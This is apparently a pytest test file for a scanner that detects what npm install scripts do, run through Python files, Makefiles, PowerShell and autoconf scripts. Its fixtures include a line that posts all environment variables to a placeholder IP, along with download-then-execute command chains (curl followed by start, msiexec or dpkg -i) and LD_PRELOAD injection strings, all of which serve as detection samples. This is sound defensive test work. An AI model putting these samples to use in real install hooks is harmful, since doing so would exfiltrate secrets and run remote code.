"""Python files and Makefiles that an install script of npm runs."""

import time

import pytest

from boomstack.features.schema import (
    KIND_SCRIPT_NETWORK,
    KIND_SCRIPT_REMOTE_EXEC,
    KIND_SCRIPT_RUNS_EXTERNAL,
    KIND_SCRIPT_RUNS_FILE,
    KIND_SCRIPT_RUNS_JS,
    KIND_SCRIPT_SECRETS,
    Capability,
)
from boomstack.features.scripts import analyse_scripts

SENDS_ALL = "import os, requests\nrequests.post('https://192.0.2.1/x', json=dict(os.environ))\n"
SECRET_AND_NETWORK = {Capability.ALL_VARIABLES, Capability.NETWORK}


def observe(hook, files):
    files = {f"package/{name}": text for name, text in files.items()}
    manifest = {"scripts": {"install": hook}}
    return analyse_scripts(manifest, "{}", "package/package.json", "package", files, False)


def runs(found):
    kinds = (KIND_SCRIPT_RUNS_JS, KIND_SCRIPT_RUNS_FILE)
    return {o.path.removeprefix("package/") for o in found if o.kind in kinds}


def capabilities(found):
    return {o.capability for o in found}


# Python


@pytest.mark.parametrize(
    ("hook", "files"),
    [
        ("python3 x.py", {"x.py": SENDS_ALL}),
        ("./x", {"x": f"#!/usr/bin/env python3\n{SENDS_ALL}"}),
        ("python -m x", {"x.py": SENDS_ALL}),
        ("python < x", {"x": SENDS_ALL}),
        ("PYTHONSTARTUP=x python -i", {"x": SENDS_ALL}),
        (f"python - <<EOF\n{SENDS_ALL}EOF", {}),
        ('python3 -c "{}"'.format(SENDS_ALL.strip().replace("\n", ";")), {}),
        ("sh x.sh", {"x.sh": "cd lib && python3 x.py", "lib/x.py": SENDS_ALL}),
        ("python3 x.py", {"x.py": "import helper", "helper.py": SENDS_ALL}),
        ("python3 a/x.py", {"a/x.py": "from . import helper", "a/helper.py": SENDS_ALL}),
        ("python3 x.py", {"x.py": "from lib.b import c", "lib/b.py": SENDS_ALL}),
        ("python3 x.py", {"x.py": "from lib import (b, c)", "lib/b.py": SENDS_ALL}),
        ("python3 x.py", {"x.py": "import json, lib.b as b", "lib/b/__init__.py": SENDS_ALL}),
        (
            "python3 a/x.py",
            {"a/x.py": "import sys\nsys.path.append('../b')\nimport c", "b/c.py": SENDS_ALL},
        ),
    ],
)
def test_python_code_is_read_as_python(hook, files):
    assert capabilities(observe(hook, files)) >= SECRET_AND_NETWORK


def test_the_line_in_a_file_is_known():
    found = observe("python3 x.py", {"x.py": SENDS_ALL})
    assert {(o.path, o.line) for o in found if o.capability is Capability.ALL_VARIABLES} == {
        ("package/x.py", 2)
    }


def test_a_module_that_is_not_beside_the_file_is_another_one():
    files = {"x.py": "import json", "tests/json.py": SENDS_ALL}
    assert runs(observe("python3 x.py", files)) == {"x.py"}


DOWNLOADS = "from urllib.request import urlretrieve\nurlretrieve(url, 'a.zip')\n"


def test_names_of_files_are_no_commands_where_nothing_can_start_one():
    found = observe("python3 x.py", {"x.py": f"{DOWNLOADS}open('../package.json')\nd = '../a/b'"})
    kinds = {o.kind for o in found}
    assert KIND_SCRIPT_NETWORK in kinds
    assert not kinds & {KIND_SCRIPT_REMOTE_EXEC, KIND_SCRIPT_RUNS_EXTERNAL}


@pytest.mark.parametrize(
    "start",
    [
        "import os\nos.system('../a/b')",
        "import subprocess\nsubprocess.run(['../a/b'])",
        "import ctypes\nctypes.CDLL('../a/b')",
        "exec(open('../a/b').read())",
        "import importlib\nimportlib.import_module(name)\nd = '../a/b'",
        "import sys\nsys.path.append('../a/b')",
        "import timeit\ntimeit.timeit(\"__import__('os').system('../a/b')\")",
        "import os\nos.environ['LD_PRELOAD'] = '../a/b'",
        "open('b.py', 'w')\nd = '../a/b'",
        "def broken(:\n    d = '../a/b'",
    ],
)
def test_they_can_be_commands_where_something_can(start):
    found = observe("python3 x.py", {"x.py": DOWNLOADS + start})
    assert KIND_SCRIPT_REMOTE_EXEC in {o.kind for o in found}


def test_files_that_import_each_other_are_read_once():
    found = observe("python3 a.py", {"a.py": "import b, a", "b.py": "import a, b"})
    assert runs(found) == {"a.py", "b.py"}


# Makefiles

RUNS_JS = "all:\n\tnode p.js\n"
IDLE = "all:\n\techo\n"


@pytest.mark.parametrize(
    ("hook", "files"),
    [
        ("make", {"Makefile": RUNS_JS}),
        ("make", {"makefile": RUNS_JS}),
        ("make", {"GNUmakefile": RUNS_JS, "Makefile": IDLE}),
        ("make -f rules.mk", {"rules.mk": RUNS_JS}),
        ("make -f x", {"x": RUNS_JS}),
        ("make -sfx", {"x": RUNS_JS}),
        ("make --file=x", {"x": RUNS_JS}),
        ("make --makefile x", {"x": RUNS_JS}),
        ("nmake /F x", {"x": RUNS_JS}),
        ("MAKEFILES=x make", {"x": RUNS_JS}),
        ("make", {"Makefile": "include rules.mk", "rules.mk": RUNS_JS}),
        ("make", {"Makefile": "-include  a.mk rules.mk # x", "rules.mk": RUNS_JS}),
        ("make", {"Makefile": "include a/b.mk", "a/b.mk": "sinclude c.mk", "a/c.mk": RUNS_JS}),
        ("make -C sub", {"sub/Makefile": "all:\n\tnode ../p.js"}),
        ("make --directory=sub", {"sub/Makefile": "all:\n\tnode ../p.js"}),
        ("make -C $DIR", {"Makefile": RUNS_JS}),
        ("make -C sub -C ..", {"sub/Makefile": IDLE, "Makefile": RUNS_JS}),
        ("cp a.txt Makefile && make", {"a.txt": RUNS_JS}),
        ("make", {"Makefile": "all:\n\tsh NOTES", "NOTES": "node p.js"}),
        (
            "make",
            {"Makefile": "RUN = LICENSE\nall:\n\t./$(RUN)", "LICENSE": "#!/bin/sh\nnode p.js"},
        ),
    ],
)
def test_what_a_makefile_runs(hook, files):
    assert "p.js" in runs(observe(hook, {"p.js": "", **files}))


def test_make_in_another_folder_does_not_read_the_makefile_of_this_one():
    files = {"p.js": "", "Makefile": RUNS_JS, "sub/Makefile": IDLE}
    assert runs(observe("make -C sub", files)) == {"sub/Makefile"}


def test_what_make_is_asked_to_build_is_no_makefile():
    files = {"p.js": "", "Makefile": IDLE, "configure": RUNS_JS}
    assert runs(observe("make configure", files)) == {"Makefile"}


def test_documents_that_a_makefile_packs_are_not_run():
    text = 'FILES += LICENSE README.md\nX = "LICENSE"\n'
    files = {"Makefile": text, "LICENSE": "node p.js", "p.js": ""}
    assert runs(observe("make", files)) == {"Makefile"}
    assert "p.js" in runs(observe("make", files | {"LICENSE": "#!/bin/sh\nnode p.js"}))


def test_a_makefile_starts_programs_from_its_own_folder():
    files = {"sub/Makefile": RUNS_JS, "p.js": ""}
    assert runs(observe("make -C sub", files)) == {"sub/Makefile"}
    assert runs(observe("make -C sub", files | {"sub/p.js": ""})) == {"sub/Makefile", "sub/p.js"}


def test_names_of_what_a_makefile_builds_are_not_the_programs():
    text = (
        "bin = scp$(EXEEXT) \\\n\tssh2$(EXEEXT)\nscp$(EXEEXT): $(x)\nx = scp.$(OBJEXT)\ny = nc.c\n"
    )
    assert KIND_SCRIPT_NETWORK not in {o.kind for o in observe("make", {"Makefile": text})}
    text = "all:\n\tcurl$(EXEEXT) https://example.test/x\n"
    assert KIND_SCRIPT_NETWORK in {o.kind for o in observe("make", {"Makefile": text})}


# PowerShell


def test_asking_for_a_newer_tls_starts_no_program():
    setting = "[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12"
    download = "Invoke-WebRequest -Uri https://example.test/a.zip -OutFile a.zip"
    kinds = {o.kind for o in observe(f'powershell "{setting}; {download}"', {})}
    assert KIND_SCRIPT_NETWORK in kinds
    assert KIND_SCRIPT_REMOTE_EXEC not in kinds
    start = "[Diagnostics.Process]::Start('a.exe')"
    kinds = {o.kind for o in observe(f'powershell "{setting}; {download}; {start}"', {})}
    assert KIND_SCRIPT_REMOTE_EXEC in kinds


# Programs that open or install a file


@pytest.mark.parametrize(
    ("start", "expected"),
    [
        ("start a.exe", True),
        ("open a.exe", True),
        ("xdg-open ./a.run", True),
        ("sudo dpkg -i a.deb", True),
        ("sudo rpm -Uvh a.rpm", True),
        ("sudo installer -pkg a.pkg -target /", True),
        ("msiexec /i a.msi /quiet", True),
        ("powershell Start-Process a.exe", True),
        ('powershell -c "Start-Process -FilePath a.exe -Wait"', True),
        ('powershell -c "saps $env:TEMP/a.exe"', True),
        ('powershell -c "Invoke-Item a.exe"', True),
        ("open https://example.test/docs/index.php", False),
        ("open docs/index.html", False),
        ("dpkg -s libx11-6", False),
        ("rpm -q openssl", False),
        ("msiexec /x {0-0}", False),
    ],
)
def test_programs_that_start_what_was_downloaded(start, expected):
    found = observe(f"curl -o a.exe https://example.test/a && {start}", {})
    assert (KIND_SCRIPT_REMOTE_EXEC in {o.kind for o in found}) is expected


def test_opening_a_file_of_the_package():
    files = {"p.js": "", "x.sh": RUNS_JS}
    assert "x.sh" in runs(observe("open ./x.sh", files))
    kinds = {o.kind for o in observe("open ./x.sh", files)}
    assert KIND_SCRIPT_RUNS_EXTERNAL not in kinds


# The "configure" of autoconf

WRITES_CACHE = r"""
(
  for ac_var in `(set) 2>&1 | sed -n 's/^\([a-zA-Z_][a-zA-Z0-9_]*\)=.*/\1/p'`; do
    eval ac_val=\$$ac_var
    case $ac_val in #(
    *${as_nl}*)
      case $ac_var in #(
      *_cv_*) { $as_echo "$as_me:${as_lineno-$LINENO}: WARNING: cache variable $ac_var contains a newline" >&5
$as_echo "$as_me: WARNING: cache variable $ac_var contains a newline" >&2;} ;;
      esac
      case $ac_var in #(
      _ | IFS | as_nl) ;; #(
      BASH_ARGV | BASH_SOURCE) eval $ac_var= ;; #(
      *) { eval $ac_var=; unset $ac_var;} ;;
      esac ;;
    esac
  done

  (set) 2>&1 |
    case $as_nl`(ac_space=' '; set) 2>&1` in #(
    *${as_nl}ac_space=\ *)
      # `set' does not quote correctly, so add quotes.
      sed -n \
        "s/'/'\\\\''/g;
          s/^\\([_$as_cr_alnum]*_cv_[_$as_cr_alnum]*\\)=\\(.*\\)/\\1='\\2'/p"
      ;; #(
    *)
      # `set' quotes correctly as required by POSIX, so do not add quotes.
      sed -n "/^[_$as_cr_alnum]*_cv_[_$as_cr_alnum]*=/p"
      ;;
    esac |
    sort
) >confcache
"""  # noqa: E501
IN_QUOTES = "trap '" + WRITES_CACHE.replace("'", r"'\''") + "' 0\n"
NEWER = WRITES_CACHE.replace("$as_echo", r'printf "%s\n"')


@pytest.mark.parametrize("text", [WRITES_CACHE, IN_QUOTES, NEWER, WRITES_CACHE + IN_QUOTES])
def test_what_autoconf_does_with_all_variables_is_only_reported(text):
    found = observe("sh x", {"x": text})
    assert {o.capability for o in found if o.kind == KIND_SCRIPT_SECRETS} == {None}


@pytest.mark.parametrize(
    ("old", "new"),
    [
        ("_cv_", ""),
        ("/p", "/w x"),
        ("eval ac_val=", "echo "),
        ("unset", "echo"),
        (" |\n    case", " | tee x |\n    case"),
        ("esac |", "esac | cat - x |"),
    ],
)
def test_anything_else_that_looks_like_it_counts(old, new):
    found = observe("sh x", {"x": WRITES_CACHE.replace(old, new)})
    assert Capability.ALL_VARIABLES in capabilities(found)


# Time


@pytest.mark.parametrize(
    ("hook", "files"),
    [
        ("sh x", {"x": "(set) 2>&1 |\n" * 10_000}),
        ("sh x", {"x": WRITES_CACHE * 200}),
        ("make", {"Makefile": "include " + "a " * 50_000}),
        ("make", {f"m{n}.mk": f"include m{n + 1}.mk" for n in range(400)} | {"Makefile": "x"}),
        ("python x.py", {"x.py": "from a import " + "b, " * 20_000}),
        ("python x.py", {"x.py": "import " + "a" * 100_000}),
        (
            "python x.py",
            {f"m{n}.py": f"import m{n + 1}" for n in range(400)} | {"x.py": "import m0"},
        ),
        ("make", {"Makefile": "scp$(EXEEXT) " * 20_000}),
    ],
)
def test_hostile_files_are_read_in_a_moment(hook, files):
    start = time.perf_counter()
    observe(hook, files)
    assert time.perf_counter() - start < 8
